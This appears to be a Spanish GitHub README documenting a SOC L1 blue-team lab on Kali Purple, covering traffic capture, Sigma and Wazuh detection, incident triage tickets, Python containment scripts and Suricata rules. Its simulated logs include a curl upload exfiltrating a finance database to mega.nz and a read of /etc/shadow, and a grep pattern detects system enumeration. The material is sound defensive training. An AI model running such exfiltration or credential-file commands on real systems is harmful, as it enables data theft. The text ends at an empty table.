![](./img/banner_kali.jpg)

# Kali-Purple-SOC-Ops - Suite Defensiva SOC L1

Este repositorio es la continuación operativa de [![Linux-SOC-Labs](https://img.shields.io/badge/Linux--SOC--Labs-c5a3ff?style=flat)](https://github.com/gutierrezsebasg/Linux-SOC-Labs). Aquí documento el despliegue y uso de la suite defensiva de **Kali Purple** orientado al rol de **SOC Analyst L1 / Blue Team**, enfocado en Detect, Protect y Respond.

<p align="center">
  <a href="#m1"><img src="https://img.shields.io/badge/M1-DESPLIEGUE-c5a3ff?style=for-the-badge" /></a>
  <a href="#m2"><img src="https://img.shields.io/badge/M2-TRÁFICO-c5a3ff?style=for-the-badge" /></a>
  <a href="#m3"><img src="https://img.shields.io/badge/M3-DETECCIÓN-c5a3ff?style=for-the-badge" /></a>
  <a href="#m4"><img src="https://img.shields.io/badge/M4-TRIAGE-c5a3ff?style=for-the-badge" /></a>
  <a href="#m5"><img src="https://img.shields.io/badge/M5-SOAR_AUTOMATIZACIÓN-c5a3ff?style=for-the-badge" /></a>
  <a href="#m6"><img src="https://img.shields.io/badge/M6-SIEM_CONSOLA-c5a3ff?style=for-the-badge" /></a>
  <a href="#m7"><img src="https://img.shields.io/badge/M7-THREAT_INTEL-c5a3ff?style=for-the-badge" /></a>
  <a href="#m8"><img src="https://img.shields.io/badge/M8-IPTABLES_SOAR-c5a3ff?style=for-the-badge" /></a>
  <a href="#m9"><img src="https://img.shields.io/badge/M9-FIRMAS_PROPIAS-c5a3ff?style=for-the-badge" /></a>
  <a href="#m10"><img src="https://img.shields.io/badge/M10-CONSOLIDACIÓN-c5a3ff?style=for-the-badge" /></a>
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Kali_Purple-557C94?style=flat&logo=kalilinux&logoColor=white" />
  <img src="https://img.shields.io/badge/Python-3776AB?style=flat&logo=python&logoColor=white" />
  <img src="https://img.shields.io/badge/Bash-4EAA25?style=flat&logo=gnubash&logoColor=white" />
  <img src="https://img.shields.io/badge/SOC_L1-Defend_Monitor_Respond-c5a3ff" />
</p>

<img width="800" height="4" alt="imagen" src="https://github.com/user-attachments/assets/573bb79d-ea66-44ed-a584-19021d21e696" />

<a id="m1"></a>
## Módulo 1: Despliegue, Auditoría y Verificación del Entorno [Completado]

<details open>
<summary><b>Objetivo: Dejé mi estación L1 operativa - audité 4 herramientas y validé captura en vivo</b></summary>

### Descripción General
Auditoría de la suite defensiva nativa de **Kali Purple**. Resolución de dependencias faltantes y validación de captura en vivo para habilitar operaciones SOC L1.

### Comandos y Herramientas Utilizadas
```bash
# 1. Verificación de binarios defensivos nativos
which tshark tcpdump ufw

# 2. Actualización e instalación fase Protect
sudo apt update && sudo apt install ufw -y

# 3. Despliegue forense fase Respond (repo oficial)
git clone [https://github.com/volatilityfoundation/volatility3.git](https://github.com/volatilityfoundation/volatility3.git)
cd volatility3 && python3 vol.py --help

# 4. Validación de captura en vivo
sudo tshark -i any -c 10
```

### Matriz de Herramientas Auditadas
| Herramienta | NIST | Estado | Uso en SOC L1 |
| :--- | :---: | :---: | :--- |
| **Tshark** | Detect | ![Verificado](https://img.shields.io/badge/Verificado-c5a3ff) | Inspección y filtrado de tráfico `.pcap` |
| **Tcpdump** | Detect | ![Verificado](https://img.shields.io/badge/Verificado-c5a3ff) | Captura rápida en interfaces |
| **Volatility 3** | Respond | ![Clonado](https://img.shields.io/badge/Clonado-c5a3ff) | Análisis forense de memoria RAM |
| **UFW** | Protect | ![Instalado](https://img.shields.io/badge/Instalado-c5a3ff) | Contención por reglas de firewall |

### Evidencia de Análisis
<p align="center">
  <img src="./img/tshark-evidencia.jpg" width="85%" alt="Evidencia Tshark 10 paquetes" />
</p>

> **Validación:** Captura de 10 paquetes con `tshark -i any -c 10`. Timestamp correcto, IP origen `10.0.2.15`, resolución DNS hacia `8.8.8.8` y tráfico TCP `443`. Estación L1 operativa.

### Resultado
**Estación Kali Purple L1 operativa.** Binarios de Detect y Protect verificados. Herramienta de Respond aprovisionada manualmente por conflicto de firmas GPG en repos por defecto. Lista para Módulo 2.

</details>

<img width="800" height="4" alt="imagen" src="https://github.com/user-attachments/assets/fbe1f186-6bec-4ced-80c7-68825271e047" />

<a id="m2"></a>
## Módulo 2: Análisis de Tráfico de Red [Completado]

<details>
<summary><b>Objetivo: Dejé mi captura lista - capturé 13 paquetes HTTP y validé User-Agent en claro</b></summary>

### Descripción General
Captura y análisis de tráfico HTTP con `tcpdump` para trazar una petición web completa y validar la exposición de `User-Agent` en texto claro. Generación de `.pcap` como evidencia forense L1.

### Comandos y Herramientas Utilizadas
```bash
# 1. Captura y guardado de tráfico HTTP
sudo tcpdump -i eth0 -w captura_modulo2.pcap 'tcp port 80'

# 2. Generación de petición con User-Agent personalizado (segunda pestaña)
curl -A "Nikto-Test-SOC" [http://httpbin.org/get](http://httpbin.org/get)

# 3. Lectura y validación del .pcap
tcpdump -nn -r captura_modulo2.pcap

# 4. Filtrado de paquetes con payload real
tcpdump -nn -r captura_modulo2.pcap 'tcp port 80 and (((ip[2:2] - ((ip[0]&0xf)<<2)) - ((tcp[12]&0xf0)>>2)) != 0)'

# 5. Inspección en claro para validar cabecera
tcpdump -A -nn -r captura_modulo2.pcap 'tcp port 80'
```

### Secuencia de Paquetes y Trazabilidad
| Evento / Paquete | Flags | Descripción Técnica |
| :--- | :---: | :--- |
| **Inicio de sesión** | `[S]`, `[S.]`, `[.]` | Handshake completo SYN / SYN-ACK / ACK |
| **Petición HTTP** | `[P.]` | Envío `GET` con `User-Agent: Nikto-Test-SOC` en claro |
| **Respuesta** | `[P.] 200 OK` | Servidor responde JSON |
| **Cierre** | `[F.]`, `[.]` | Terminación ordenada TCP |

### Evidencia de Análisis
<p align="center">
  <img src="./img/tcpdump.evidencia.jpg" width="85%" alt="Evidencia tcpdump 13 paquetes" />
</p>

> **Validación:** Archivo `captura_modulo2.pcap` con 13 paquetes validados. Flujo completo capturado y cabecera `Nikto-Test-SOC` verificada con flag `-A` en texto plano.

### Resultado
**Tráfico HTTP capturado y validado.** Ajusté la interfaz y usé `-A` para verificar el `User-Agent` en texto claro. Se generó, guardó e inspeccionó el `.pcap` con 13 paquetes como evidencia L1.

</details>

<img width="800" height="4" alt="imagen" src="https://github.com/user-attachments/assets/9740adf3-842e-490e-a636-3f2a67bb7677" />

<a id="m3"></a>
## Módulo 3: Análisis de Amenazas, Logs & Reglas Defensivas [Completado]

<details>
<summary><b>Objetivo: Lab de detección listo - traduje 1 regla Sigma a grep y validé 3 comandos de post-explotación</b></summary>

### Descripción General
Creación y traducción de reglas de detección con **Sigma** para estandarizar lógica de detección independiente del SIEM. Resolución de dependencias descontinuadas de `sigmatools` (predecesor de `sigma-cli`) aislando el entorno con `venv` y validación del patrón en consola.

### Comandos y Herramientas Utilizadas
```bash
# 1. Configuración de entorno aislado para sigmatools
python3 -m venv venv
source venv/bin/activate
pip install setuptools sigmatools

# 2. Traducción de regla YAML a patrón ejecutable
sigmac -t grep regla_prueba.yml

# 3. Generación de logs de prueba con actividad normal y maliciosa
echo -e "usuario ejecutando cat /etc/passwd\noperacion normal\nuname -a ejecutado" > tus_logs.txt

# 4. Validación de detección con patrón generado
grep -P -i '^(?:.*.*cat /etc/passwd.*|.*.*uname -a.*|.*.*id.*)' tus_logs.txt
```

### Regla y Patrón Generado
| Fase | Artefacto | Detalle |
| :--- | :--- | :--- |
| **Regla origen** | `regla_prueba.yml` | Detección de enumeración/post-explotación (`cat /etc/passwd`, `uname -a`, `id`) |
| **Traducción** | `sigmac -t grep` | Conversión a regex ejecutable en terminal |
| **Patrón final** | `grep -P -i` | `^(?:.*.*cat /etc/passwd.*\|.*.*uname -a.*\|.*.*id.*)` |

### Matriz de Herramientas Auditadas
| Herramienta | NIST | Estado | Uso en SOC L1 |
| :--- | :---: | :---: | :--- |
| **Sigma / Sigmac** | Detect | <img src="https://img.shields.io/badge/Traducido-c5a3ff" /> | Estandarización de reglas agnósticas de SIEM |
| **Python venv** | N/A | <img src="https://img.shields.io/badge/Aislado-c5a3ff" /> | Aislamiento de dependencias legacy |
| **Grep -P** | Detect | <img src="https://img.shields.io/badge/Validado-c5a3ff" /> | Validación de detección sobre logs |

### Evidencia de Análisis
<p align="center">
  <img src="./img/evidencia-sigma.jpg" width="85%" alt="Evidencia Sigma a grep" />
</p>

> **Validación:** Entorno virtual activo, conversión exitosa de `regla_prueba.yml` a patrón grep y filtrado correcto de 2 líneas maliciosas sobre `tus_logs.txt`.

### Resultado
**Regla defensiva operativa en terminal.** Aislé dependencias con `venv` y validé la lógica de detección directamente sobre logs de prueba.

</details>

<img width="800" height="4" alt="imagen" src="https://github.com/user-attachments/assets/bcb8a8c8-5fa7-4c7d-bed7-eba8e3ec3e3d" />

<a id="m4"></a>
## Módulo 4: Gestión, Triage y Documentación de Incidentes SOC L1 [Ejercicio Simulado]

<details>
<summary><b>Objetivo: Triage L1 documentado - clasifiqué 3 alertas simuladas (2 VP y 1 FP) con criterio de escalamiento a L2</b></summary>

### Descripción General
Ejercicio *tabletop* de triaje y documentación de 3 alertas simuladas como analista L1: diferenciación entre verdadero positivo (VP) y falso positivo (FP), contención inicial y criterio de escalamiento a L2 ante exfiltración confirmada.

### Matriz de Incidentes (Resumen Ejecutivo)
| Ticket | Severidad | Clasificación | Estado | Acción L1 |
| :--- | :---: | :---: | :---: | :--- |
| **SOC-INC-2026-001** | Crítica | <img src="https://img.shields.io/badge/VP_Verdadero_Positivo-ff6b6b" /> | <img src="https://img.shields.io/badge/Cerrado-c5a3ff" /> | Bloqueo de cuenta |
| **SOC-INC-2026-002** | Crítica | <img src="https://img.shields.io/badge/VP_Exfiltracion-ff6b6b" /> | <img src="https://img.shields.io/badge/Escalado_L2-ffa500" /> | Aislamiento + Escalamiento |
| **SOC-INC-2026-003** | Baja | <img src="https://img.shields.io/badge/FP_Legitimo-4caf50" /> | <img src="https://img.shields.io/badge/Cerrado-c5a3ff" /> | Cierre sin contención |

### Ticket #1: Acceso No Autorizado a Archivos Críticos
**ID:** `SOC-INC-2026-001` | **Fecha:** `2026-10-18T20:15:00Z` | **Host:** `SOC-PC-01`

**Resumen:** Usuario `invitado_01` sin privilegios intentó leer `/etc/shadow` vía `sudo cat`. Archivo con hashes de contraseñas; marcado como crítico.

**Evidencia (Log del escenario):**
```text
2026-10-18T20:15:00Z SOC-PC-01 sudo: invitado_01 : TTY=pts/1 ; PWD=/home/invitado_01 ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
```

**Acción L1:**
1. Bloqueo inmediato de `invitado_01`
2. Revisión de `/etc/sudoers` por posible mala configuración
3. Notificación a sysadmin

### Ticket #2: Detección y Exfiltración de Datos (Escalamiento a L2)
**ID:** `SOC-INC-2026-002` | **Fecha:** `2026-10-18T03:30:00Z` | **Host:** `SOC-FINANCE-01`

**Resumen:** Actividad fuera de horario. Cuenta `admin_maint` ejecuta escaneo `nmap -sS -p 1-65535 192.168.1.0/24` y exfiltra `db_finance.zip` hacia `mega.nz` con `curl`.

**Evidencia (Log del escenario):**
```text
2026-10-18T03:30:12Z SOC-FINANCE-01 bash_history: admin_maint : COMMAND=nmap -sS -p 1-65535 192.168.1.0/24
2026-10-18T03:32:45Z SOC-FINANCE-01 bash_history: admin_maint : COMMAND=curl -F "file=@/var/backups/db_finance.zip" [https://mega.nz/upload](https://mega.nz/upload)
```

**Acción L1 -> L2:**
1. **Contención L1:** Aislamiento de red de `SOC-FINANCE-01` para cortar la exfiltración
2. **Escalamiento:** Traspaso a L2/IR por exfiltración confirmada y posible movimiento lateral

### Ticket #3: Script de Mantenimiento Legítimo (Falso Positivo)
**ID:** `SOC-INC-2026-003` | **Fecha:** `2026-10-18T14:15:00Z` | **Severidad:** Baja

**Resumen:** Alerta por `actualizar_firmas.ps1` en equipo de marketing. Validado con TI como despliegue autorizado.

**Acción y Cierre:**
- Validado en canal oficial `#it-ops` con ticket de cambio `CR-8492`
- Cierre como FP sin contención

### Resultado
**Triage L1 completado.** 3 incidentes documentados con evidencia, contención y criterio de escalamiento (2 VP cerrados/escalados y 1 FP validado).

</details>

<img width="800" height="4" alt="imagen" src="https://github.com/user-attachments/assets/dfddb146-af31-4d48-b567-4fd047532b57" />

<a id="m5"></a>
## Módulo 5: Playbooks de Respuesta a Incidentes y Automatización con Python (SOAR L1) [Completado]

<details>
<summary><b>Objetivo: Playbook SOAR listo - documenté IR-01 bajo NIST y automaticé detección de brute force SSH en Python</b></summary>

### Descripción General
Integración del marco de respuesta a incidentes **NIST SP 800-61** con automatización práctica en Python para tareas de SOC L1: playbook estandarizado + script que parsea logs, detecta el umbral y propone el comando de contención sin bloquear a ciegas en producción.

### 1. Marco Teórico: Playbook IR-01 - Fuerza Bruta SSH
**MITRE ATT&CK:** `T1110 - Brute Force` | **NIST:** Respond

| Fase NIST | Acción L1 | Herramienta |
| :--- | :--- | :--- |
| **Preparación** | Auditoría `/var/log/auth.log` + reglas firewall | `auditd`, `ufw` |
| **Detección y Análisis** | Monitoreo de `Failed password` repetitivos | `grep`, `soar_l1_responder.py` |
| **Contención** | Bloqueo de IP origen | `sudo ufw deny from <IP> to any` |
| **Erradicación** | Auditoría de logins exitosos desde IP maliciosa | `auth.log`, `lastlog` |
| **Post-Incidente** | Ticket + actualización de blocklist | Documentación |

### 2. Automatización SOC L1 con Python
Script que analiza logs, extrae IPs mediante regex, evalúa un umbral de laboratorio (`UMBRAL_ALERTA = 3`; ajustable a 5–10+ en producción) y sugiere el comando de mitigación para validación humana L1.

**Log de prueba (`prueba_log.txt`):**
```text
Oct 18 20:15:01 SOC-PC-01 sshd[1234]: Failed password for root from 192.168.1.105 port 22
Oct 18 20:15:03 SOC-PC-01 sshd[1234]: Failed password for root from 192.168.1.105 port 22
Oct 18 20:15:05 SOC-PC-01 sshd[1234]: Failed password for root from 192.168.1.105 port 22
```

**Código (`soar_l1_responder.py`):**
```python
#!/usr/bin/env python3
import re
import os
from collections import Counter

FAILED_AUTH_PATTERN = r"Failed password for .* from (\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})"
UMBRAL_ALERTA = 3  # Umbral reducido para prueba de laboratorio

def analizar_logs(log_path="prueba_log.txt"):
    if not os.path.exists(log_path):
        print(f"[!] Log no encontrado: {log_path}")
        return
    print(f"[*] Leyendo {log_path}...")
    with open(log_path, "r", errors="ignore") as f:
        contenido = f.read()

    ips = re.findall(FAILED_AUTH_PATTERN, contenido)
    conteo = Counter(ips)

    print("\n[+] Resultados del analisis:")
    for ip, cantidad in conteo.items():
        if cantidad >= UMBRAL_ALERTA:
            print(f"    ALERTA: IP sospechosa: {ip} ({cantidad} intentos fallidos)")
            print(f"    [ACCION SOAR L1]: sudo ufw deny from {ip} to any")
        else:
            print(f"    IP en observacion: {ip} ({cantidad} intentos)")

if __name__ == "__main__":
    analizar_logs()
```

### Matriz de Herramientas Auditadas
| Herramienta | NIST | Estado | Uso en SOC L1 |
| :--- | :---: | :---: | :--- |
| **Python + Regex** | Detect | <img src="https://img.shields.io/badge/Automatizado-c5a3ff" /> | Extracción y conteo de IPs atacantes |
| **UFW** | Contain | <img src="https://img.shields.io/badge/Propuesta-c5a3ff" /> | Sugerencia de contención L1 |
| **Playbook IR-01** | Respond | <img src="https://img.shields.io/badge/Documentado-c5a3ff" /> | Procedimiento estándar NIST |

### Evidencia de Análisis
<p align="center">
  <img src="./img/evidencia-python.png" width="85%" alt="Evidencia SOAR L1 Python" />
</p>

> **Validación:** Script ejecutado sobre `prueba_log.txt`. Detección de `192.168.1.105` con 3 intentos fallidos y generación automática de la propuesta `ufw deny`.

### Resultado
**Playbook IR-01 documentado y automatizado.** Paso de búsqueda manual en logs a análisis automatizado en Python con criterio de validación L1.

</details>

<img width="800" height="4" alt="imagen" src="https://github.com/user-attachments/assets/8fdeffe5-92cb-4ef1-a331-e62068dfcc83" />

<a id="m6"></a>
## Módulo 6: Escenario SIEM y Gestión de Operaciones SOC [Simulación Tabletop]

<details>
<summary><b>Objetivo: Escenario SIEM documentado - definí queries DQL/Lucene de Wazuh para fuerza bruta SSH y documenté INC-2026-1023-01 como VP escalado a L2</b></summary>

### Descripción General
Escenario *tabletop* de operación sobre consola **Wazuh SIEM**, pasando del análisis manual en `/var/log/auth.log` a consultas estructuradas con **DQL / Lucene** sobre campos normalizados (`rule.id`, `rule.groups`, `rule.level`, `data.srcip`). Este incidente (`INC-2026-1023-01`) sirve de hilo conductor real para el enriquecimiento OSINT en M7, la contención en M8 y la ingeniería de reglas en M9.

### 1. Flujo Conceptual Aplicado al Escenario SIEM
| Concepto | Aplicación en el Escenario L1 |
| :--- | :--- |
| **Ingesta** | Recolección centralizada de `auth.log` y eventos IDS (Suricata) |
| **Normalización** | Mapeo de log crudo a campos `data.srcip`, `rule.id`, `data.dstuser`, `rule.level` |
| **Correlación** | Agrupación de 24 fallos en 30 segundos seguidos de un acceso exitoso |
| **Enriquecimiento** | Validación externa del IoC (`185.220.101.5`) por CLI y AbuseIPDB (ejecutado en M7) |
| **Triaje** | Clasificación como Verdadero Positivo al confirmarse autenticación exitosa |

### 2. Búsqueda y Caza de Amenazas (DQL / Lucene en Wazuh Dashboard)
```text
# 1. Fuerza bruta SSH detectada por reglas nativas de Wazuh (5712 / 5763)
rule.id: (5712 OR 5763)

# 2. Correlación de alertas SSH de severidad alta y logins exitosos (5715) por IP origen
rule.groups: "sshd" AND data.srcip: "185.220.101.5" AND (rule.level >= 8 OR rule.id: 5715)
```

### 3. Ticket de Incidente: INC-2026-1023-01

| Campo | Detalle |
| :--- | :--- |
| **ID** | `INC-2026-1023-01` |
| **Estado** | ![Escalado L2](https://img.shields.io/badge/Escalado_L2-ffa500) |
| **Analista** | `@gutierrezsebasg` - SOC L1 |
| **Fecha** | `2026-10-23` |
| **Severidad** | ![ALTA Nivel 10](https://img.shields.io/badge/ALTA_Nivel_10-ff6b6b) |

**A. Resumen de la Alerta**
- **Reglas Wazuh:** `5712 / 5763` (SSHD brute force, nivel 10) correlacionada con `5715` (SSHD authentication success)
- **IP Origen:** `185.220.101.5` (Externa - validada como Tor Exit Node en M7)
- **Host Afectado:** `srv-db-prod-01` (`192.168.10.50`)
- **Usuario Impactado:** `root`

**B. Hallazgos del Triaje**
```text
2026-10-23T... srv-db-prod-01 sshd: 24 intentos fallidos en 30s desde 185.220.101.5 (Rule 5712/5763)
2026-10-23T... srv-db-prod-01 sshd: Accepted password for root from 185.220.101.5 (Rule 5715)
OSINT (M7): 185.220.101.5 reportada con 100% de abuso en AbuseIPDB - Tor Exit Node
```
> La correlación entre 24 intentos fallidos y un evento `Accepted password` para `root` confirma el compromiso de la cuenta.

**C. Acciones de Contención Ejecutadas / Propuestas**
1. Bloqueo prioritario de la IP en firewall (automatizado y validado en M8)
2. Cierre preventivo de sesión activa de `root` y rotación de credenciales
3. Escalamiento inmediato a L2/IR para análisis forense de `srv-db-prod-01`

**D. Veredicto y Clasificación**
- **Clasificación:** ![VP Verdadero Positivo](https://img.shields.io/badge/VP_Verdadero_Positivo-ff6b6b) - Incident
- **Causa Raíz:** Acceso `root` por contraseña expuesto a fuerza bruta SSH sin bloqueo automático ni autenticación por llaves.

### Matriz de Conceptos y Herramientas del Escenario
| Herramienta / Concepto | NIST | Modalidad | Uso en SOC L1 |
| :--- | :---: | :---: | :--- |
| **Wazuh SIEM (Reglas 5712/5763/5715)** | Detect | ![Tabletop](https://img.shields.io/badge/Tabletop-c5a3ff) | Correlación de fuerza bruta y login exitoso SSH |
| **DQL / Lucene** | Detect | ![Documentado](https://img.shields.io/badge/Documentado-c5a3ff) | Filtrado por `rule.id`, `rule.groups` y `data.srcip` |
| **AbuseIPDB / OSINT** | Respond | ![Ejecutado_M7](https://img.shields.io/badge/Ejecutado_M7-c5a3ff) | Enriquecimiento real del IoC en Módulo 7 |

### Resultado
**Escenario SIEM y ticket L1 documentados.** `INC-2026-1023-01` queda estructurado con reglas reales de Wazuh y listo para su validación OSINT real en M7, contención real en M8 y reglas custom en M9.

</details>

<img width="800" height="4" alt="linea morada" src="https://github.com/user-attachments/assets/8fdeffe5-92cb-4ef1-a331-e62068dfcc83" />

<a id="m7"></a>
## Módulo 7: Threat Intelligence y Enriquecimiento OSINT [Completado]

<details>
<summary><b>Objetivo: Enriquecimiento OSINT ejecutado - investigué 185.220.101.5 por CLI y validé 100% de abuso en AbuseIPDB</b></summary>

### Descripción General
Investigación real por CLI y fuentes abiertas del IoC `185.220.101.5` proveniente del escenario `INC-2026-1023-01` (M6). Validación de resolución inversa, ISP y reputación global antes de aplicar contención permanente.

### 1. Análisis de IoC
| Indicador | Detalle |
| :--- | :--- |
| **IP Analizada** | `185.220.101.5` |
| **Contexto** | Fuerza bruta SSH - Reglas Wazuh `5712 / 5763` (24 intentos en 30s) |
| **Origen ticket** | `INC-2026-1023-01` - `srv-db-prod-01` |

### 2. Comandos y Herramientas Utilizadas
```bash
# 1. Resolución DNS inversa por CLI
dig -x 185.220.101.5 +short

# 2. Validación de organización / ISP
whois 185.220.101.5 | grep -i org

# 3. Consulta OSINT
# Verificación de reputación en AbuseIPDB (IP Checker)
```

### Desglose de Hallazgos Técnicos
| Fuente | Resultado | Qué confirma |
| :--- | :--- | :--- |
| **dig -x** | `berlin01.tor-exit.artikel10.org.` | Tráfico originado en un nodo de salida Tor |
| **AbuseIPDB** | Confidence 100% - 5.778 reportes | Historial masivo y activo de abuso |
| **WHOIS / ISP** | `Artikel10 e.V. - Alemania` | Organización conocida por operar nodos Tor |

### Matriz de Herramientas Auditadas
| Herramienta | NIST | Estado | Uso en SOC L1 |
| :--- | :---: | :---: | :--- |
| **dig** | Detect | ![Validado](https://img.shields.io/badge/Validado-c5a3ff) | Resolución inversa del IoC desde consola |
| **AbuseIPDB** | Respond | ![Consultado](https://img.shields.io/badge/Consultado-c5a3ff) | Validación de reputación global |
| **WHOIS** | Respond | ![Validado](https://img.shields.io/badge/Validado-c5a3ff) | Identificación de ISP y país origen |

### Evidencia de Análisis
<p align="center">
  <img src="./img/evidencia.osint.jpg" width="85%" alt="Evidencia Threat Intel dig + AbuseIPDB" />
</p>

> **Validación:** `dig -x 185.220.101.5 +short` devolvió `berlin01.tor-exit.artikel10.org.` y AbuseIPDB arrojó 100% de confianza de abuso con 5.778 reportes previos.

### 3. Veredicto del Analista

| Campo | Detalle |
| :--- | :--- |
| **Clasificación** | ![VP Verdadero Positivo](https://img.shields.io/badge/VP_Verdadero_Positivo-ff6b6b) |
| **Riesgo** | ![Crítico](https://img.shields.io/badge/Riesgo-Crítico-ff6b6b) |
| **Acción L1** | Bloqueo perimetral justificado con evidencia externa |

### Resultado
**IoC enriquecido y validado.** Confirmé por CLI y OSINT que `185.220.101.5` corresponde a un Tor Exit Node con historial masivo de abuso, respaldando la contención del ticket `INC-2026-1023-01`.

</details>

<img width="800" height="4" alt="imagen" src="https://github.com/user-attachments/assets/9740adf3-842e-490e-a636-3f2a67bb7677" />

<a id="m8"></a>
## Módulo 8: Automatización de Respuesta y Reglas de Firewall (Iptables) [Completado]

<details>
<summary><b>Objetivo: Contención automatizada operativa - bloqueé 185.220.101.5 en iptables con Python seguro (subprocess + validación IP) y registro en incident_response.log</b></summary>

### Descripción General
Ejecución de la contención del `INC-2026-1023-01` mediante `iptables` y un script SOAR en Python (`containment.py`). Implementa validación estricta de IP con `ipaddress`, ejecución segura sin shell (`subprocess.run`), control de duplicados (`-C`) e inserción prioritaria al inicio de la cadena (`-I INPUT 1`) con trazabilidad auditable.

### 1. Implementación del Playbook de Contención (`containment.py`)
```python
#!/usr/bin/env python3
import sys
import ipaddress
import subprocess
import datetime

LOG_FILE = "incident_response.log"

def bloquear_ip(ip_str: str) -> None:
    # 1. Validación estricta de formato IP (previene inyección de comandos)
    try:
        ip_valida = str(ipaddress.ip_address(ip_str))
    except ValueError:
        print(f"[-] Error: '{ip_str}' no es una dirección IP válida.")
        sys.exit(1)

    print(f"[+] Iniciando protocolo de contención para IP: {ip_valida}")

    # 2. Verificar si la regla ya existe para evitar duplicados
    check = subprocess.run(
        ["sudo", "iptables", "-C", "INPUT", "-s", ip_valida, "-j", "DROP"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    if check.returncode == 0:
        print(f"[!] La IP {ip_valida} ya se encuentra bloqueada en INPUT.")
        return

    # 3. Inserción prioritaria (-I INPUT 1) antes de posibles reglas ACCEPT
    res = subprocess.run(
        ["sudo", "iptables", "-I", "INPUT", "1", "-s", ip_valida, "-j", "DROP"]
    )

    if res.returncode == 0:
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"[{timestamp}] SUCCESS: IP {ip_valida} bloqueada en Firewall.\n"
        with open(LOG_FILE, "a", encoding="utf-8") as log_file:
            log_file.write(log_entry)
        print(f"[+] Contención ejecutada y registrada en {LOG_FILE}")
    else:
        print("[-] Error al aplicar la regla de contención en iptables.")

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Uso: python3 containment.py <IP>")
        sys.exit(1)
    bloquear_ip(sys.argv[1])
```

### 2. Operaciones Técnicas Validadas
| Paso | Comando | Qué valida |
| :--- | :--- | :--- |
| **Regla manual** | `sudo iptables -I INPUT 1 -s 185.220.101.5 -j DROP` | Creación prioritaria de regla de descarte |
| **Automatización** | `python3 containment.py 185.220.101.5` | Validación de IP, control de duplicados y bloqueo SOAR |
| **Auditoría** | `cat incident_response.log` | Registro con timestamp del bloqueo ejecutado |
| **Verificación** | `sudo iptables -L INPUT --line-numbers` | Listado numerado de reglas activas |
| **Limpieza** | `sudo iptables -D INPUT 1` | Eliminación de regla de prueba tras validar el laboratorio |

### Matriz de Herramientas Auditadas
| Herramienta | NIST | Estado | Uso en SOC L1 |
| :--- | :---: | :---: | :--- |
| **Iptables** | Protect | ![Operativo](https://img.shields.io/badge/Operativo-c5a3ff) | Contención perimetral prioritaria (`-I INPUT 1`) |
| **Python (`subprocess` + `ipaddress`)** | Respond | ![Automatizado](https://img.shields.io/badge/Automatizado-c5a3ff) | Script SOAR seguro sin inyección de comandos ni duplicados |
| **incident_response.log** | Respond | ![Auditado](https://img.shields.io/badge/Auditado-c5a3ff) | Trazabilidad de acciones L1 para auditoría |

### Evidencia de Análisis
<p align="center">
  <img src="./img/evidencia.iptables.jpg" width="85%" alt="Evidencia contención iptables + containment.py" />
</p>

> **Validación:** Regla aplicada y verificada con `--line-numbers`, registro escrito en `incident_response.log` con timestamp y limpieza posterior con `-D INPUT 1`. Al detectar que correr el script dos veces duplicaba reglas, se incorporó la comprobación previa con `iptables -C` y se reemplazó `os.system` por `subprocess.run` con validación de IP.

### 3. Veredicto del Analista

| Campo | Detalle |
| :--- | :--- |
| **IoC** | `185.220.101.5` - `berlin01.tor-exit.artikel10.org` |
| **Estado** | ![Contención completada](https://img.shields.io/badge/Contención_completada-c5a3ff) |
| **MTTR** | Reducido mediante automatización segura en Python + `iptables` |
| **Trazabilidad** | Log persistente en `incident_response.log` para revisión L2 |

### Resultado
**Playbook de contención operativo y endurecido.** Automaticé el aislamiento de IPs maliciosas en `iptables` evitando duplicados e inyecciones de shell, cerrando el flujo Enrich (M7) -> Contain (M8) con trazabilidad auditable.

</details>

<img width="800" height="4" alt="imagen" src="https://github.com/user-attachments/assets/573bb79d-ea66-44ed-a584-19021d21e696" />

<a id="m9"></a>
## Módulo 9: Firmas de Detección Propias - Suricata y Wazuh [Completado]

<details>
<summary><b>Objetivo: Reglas custom diseñadas - firma de red en Suricata y regla XML en Wazuh para el incidente INC-2026-1023-01</b></summary>

### Descripción General
Ingeniería de detección propia para el IoC del `INC-2026-1023-01`: una firma perimetral en **Suricata** para alertar conexiones salientes hacia el nodo Tor malicioso y una regla XML custom en **Wazuh** para detectar ejecuciones registradas en `incident_response.log`.

### 1. Regla Custom de Red (Suricata)
Detecta intentos de conexión TCP desde la red interna hacia la IP validada en M7/M8.

```text
alert tcp any any -> 185.220.101.5 any (msg:"[SOC-L1] Custom - Trafico hacia Tor Exit malicioso INC-2026-1023-01"; flow:to_server; classtype:trojan-activity; sid:1000001; rev:1;)
```

**Qué hace:**
- `any any -> 185.220.101.5 any`: alerta si algún host intenta comunicarse con la IP maliciosa
- `msg`: etiqueta personalizada registrada en `fast.log` de Suricata
- `sid:1000001`: rango de firmas custom para no colisionar con reglas oficiales

Despliegue y prueba de sintaxis en Kali Purple:
```bash
sudo nano /etc/suricata/rules/custom_rules.rules
sudo suricata -T -c /etc/suricata/suricata.yaml
sudo systemctl restart suricata
```

### 2. Regla Custom de SIEM / Host (Wazuh)
Ingesta de `incident_response.log` mediante `<localfile>` (`<log_format>syslog</log_format>`) en `/var/ossec/etc/ossec.conf` y regla XML personalizada en `/var/ossec/etc/rules/wazuh_custom_rules.xml`:

```xml
<group name="soc_custom_rules,">
  <rule id="100100" level="10">
    <match>SUCCESS: IP</match>
    <regex>SUCCESS: IP \d+\.\d+\.\d+\.\d+ bloqueada</regex>
    <description>ALERTA SOC L1: Contencion automatizada ejecutada en firewall - INC-2026-1023-01</description>
  </rule>
</group>
```

Validación de sintaxis y prueba de coincidencia:
```bash
sudo nano /var/ossec/etc/rules/wazuh_custom_rules.xml
sudo /var/ossec/bin/wazuh-logtest
# Entrada de prueba: [2026-10-28 20:08:51] SUCCESS: IP 185.220.101.5 bloqueada en Firewall.
sudo systemctl restart wazuh-manager
```

**Qué hace:**
- Evalúa líneas de texto plano ingestadas desde `incident_response.log` sin depender de reglas de integridad de archivos (FIM)
- Generaliza la detección con `<regex>` para alertar cualquier IP bloqueada por `containment.py` con severidad nivel 10

### Matriz de Herramientas Auditadas
| Herramienta | NIST | Estado | Uso en SOC L1 |
| :--- | :---: | :---: | :--- |
